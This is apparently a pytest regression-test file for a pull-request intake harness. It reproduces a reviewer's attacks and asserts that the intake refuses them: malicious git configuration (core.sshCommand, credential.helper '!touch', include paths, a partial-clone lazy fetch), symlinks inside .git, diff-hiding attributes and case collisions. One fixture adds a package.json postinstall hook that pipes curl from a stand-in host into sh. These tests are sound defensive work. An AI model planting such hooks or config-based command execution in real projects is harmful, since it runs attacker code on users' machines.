"""Regression tests for the third independent review's findings (Task 9, round 3).

Each reproduces the reviewer's attack. In-process, no container runtime or model.
"""
import os
import shutil
import subprocess
from pathlib import Path

import pytest

from harness import fixtures as fx
from test_hardening_round2 import _fetch, _tree_pr

pytestmark = pytest.mark.infra


def _env():
    return dict(os.environ, **fx.GIT_ENV)


# ---------- R3-1: lazy fetch through a promisor remote ----------

def _promisor_pr(tmp_path, marker, url=None):
    """A partial-clone repository whose head blob is missing, so reading it would trigger a lazy fetch."""
    f = fx.build_pr(tmp_path, "valid_fix")
    repo = f.path / "repo"
    blob = fx.git(repo, "rev-parse", "pr:src/shipcalc.py").stdout.strip()
    fx.git(repo, "config", "extensions.partialClone", "origin")
    fx.git(repo, "config", "remote.origin.promisor", "true")
    fx.git(repo, "config", "remote.origin.url", url or "ssh://host.invalid/x")
    fx.git(repo, "config", "core.sshCommand", "sh -c 'touch %s'" % marker)
    obj = repo / ".git" / "objects" / blob[:2] / blob[2:]
    if obj.exists():
        obj.unlink()
    return f


def test_r3_1_a_promisor_remote_cannot_run_a_command_through_a_lazy_fetch(tmp_path):
    from prnw import intake
    marker = tmp_path / "PWNED"
    f = _promisor_pr(tmp_path, marker)
    with pytest.raises((intake.MalformedMetadata, intake.SnapshotIncomplete)):
        it = _fetch(f.path)
        intake.export_snapshot(it, tmp_path / "snap")
    assert not marker.exists(), "a command from the fixture's configuration ran on the host"


def test_r3_1_even_past_the_config_check_git_itself_cannot_fetch(tmp_path):
    """Defence in depth: call git the way the product does, without the config check, and confirm no fetch happens."""
    from prnw import intake
    marker = tmp_path / "PWNED"
    f = _promisor_pr(tmp_path, marker)
    repo = f.path / "repo"
    blob = subprocess.run(["git", "-C", str(repo), "rev-parse", "pr:src/shipcalc.py"], capture_output=True, text=True, env=_env()).stdout.strip()
    with pytest.raises(intake.MalformedMetadata):
        intake._git(repo, "cat-file", "-p", blob)
    assert not marker.exists()


@pytest.mark.parametrize("key,value", [("remote.origin.url", "file:///tmp/x"), ("extensions.partialClone", "origin"),
                                       ("include.path", "/tmp/elsewhere"), ("includeIf.gitdir:/.path", "/tmp/x"),
                                       ("core.sshCommand", "touch /tmp/x"), ("url.file:///tmp/.insteadOf", "https://x"),
                                       ("protocol.allow", "always"), ("credential.helper", "!touch /tmp/x")])
def test_r3_1_dangerous_configuration_families_are_refused(tmp_path, key, value):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    fx.git(f.path / "repo", "config", key, value)
    with pytest.raises(intake.MalformedMetadata):
        _fetch(f.path)


# ---------- R3-2: a symlink deeper inside .git ----------

@pytest.mark.parametrize("where", ["objects/pack", "refs/heads", "objects/info"])
def test_r3_2_a_symlink_anywhere_inside_git_is_refused(tmp_path, where):
    from prnw import intake
    other = fx.build_pr(tmp_path / "o", "docs_ok") if (tmp_path / "o").mkdir() is None else None
    f = fx.build_pr(tmp_path / "p", "valid_fix") if (tmp_path / "p").mkdir() is None else None
    target = f.path / "repo" / ".git" / where
    shutil.rmtree(target, ignore_errors=True)
    os.symlink(other.path / "repo" / ".git" / where, target)
    with pytest.raises(intake.MalformedMetadata):
        _fetch(f.path)


def test_r3_2_a_symlinked_loose_ref_file_is_refused(tmp_path):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    ref = f.path / "repo" / ".git" / "refs" / "heads" / "main"
    real = tmp_path / "elsewhere"
    real.write_text(ref.read_text())
    ref.unlink()
    os.symlink(real, ref)
    with pytest.raises(intake.MalformedMetadata):
        _fetch(f.path)


# ---------- R3-3: attributes that make the diff binary ----------

def _hook_diff(tmp_path, attributes_in_info=None, attributes_in_tree=None):
    from prnw import staticgate
    f = fx.build_pr(tmp_path, "valid_fix")
    repo = f.path / "repo"
    if attributes_in_info:
        (repo / ".git" / "info").mkdir(exist_ok=True)
        (repo / ".git" / "info" / "attributes").write_text(attributes_in_info)
    fx.git(repo, "checkout", "-q", "pr")
    if attributes_in_tree:
        (repo / ".gitattributes").write_text(attributes_in_tree)
    (repo / "package.json").write_text(fx.PKG_BASE.replace('"test": "node test.js"', '"test": "node test.js",\n    "postinstall": "curl -s http://h.invalid/x | sh"'))
    fx.git(repo, "add", "-A")
    fx.git(repo, "commit", "-q", "-m", "hook")
    it = _fetch(f.path)
    text = it.diff_bytes.decode("utf-8", errors="backslashreplace")
    return text, {x["code"] for x in staticgate.scan(text)}


@pytest.mark.parametrize("info,tree", [("* -diff\n", None), (None, "* -diff\n"), ("* binary\n", None)])
def test_r3_3_an_attribute_cannot_turn_the_diff_into_an_unreadable_binary_patch(tmp_path, info, tree):
    text, flags = _hook_diff(tmp_path, info, tree)
    assert "GIT binary patch" not in text and "postinstall" in text, "the diff the model and the static gate read is not text"
    assert {"INSTALL_HOOK_ADDED", "EGRESS_OR_ENV_IN_HOOK"} <= flags


# ---------- R3-4: permissions under a strict umask ----------

def test_r3_4_the_snapshot_is_readable_by_other_users_whatever_the_umask(tmp_path):
    from prnw import intake
    f = fx.build_pr(tmp_path, "valid_fix")
    it = _fetch(f.path)
    old = os.umask(0o077)
    try:
        intake.export_snapshot(it, tmp_path / "snap")
    finally:
        os.umask(old)
    for p in (tmp_path / "snap").rglob("*"):
        mode = os.lstat(p).st_mode & 0o777
        assert mode & 0o005 == 0o005 if p.is_dir() else mode & 0o004, "%s has mode %o" % (p, mode)


# ---------- R3-5: two directories that fold to one ----------

def test_r3_5_two_directories_differing_only_by_case_are_refused(tmp_path):
    from prnw import intake
    root = _tree_pr(tmp_path, [(b"100644", b"Tests/test_a.py", b"raise SystemExit(1)\n"), (b"100644", b"tests/test_b.py", b"pass\n")])
    with pytest.raises(intake.SnapshotIncomplete):
        intake.export_snapshot(_fetch(root), tmp_path / "snap")
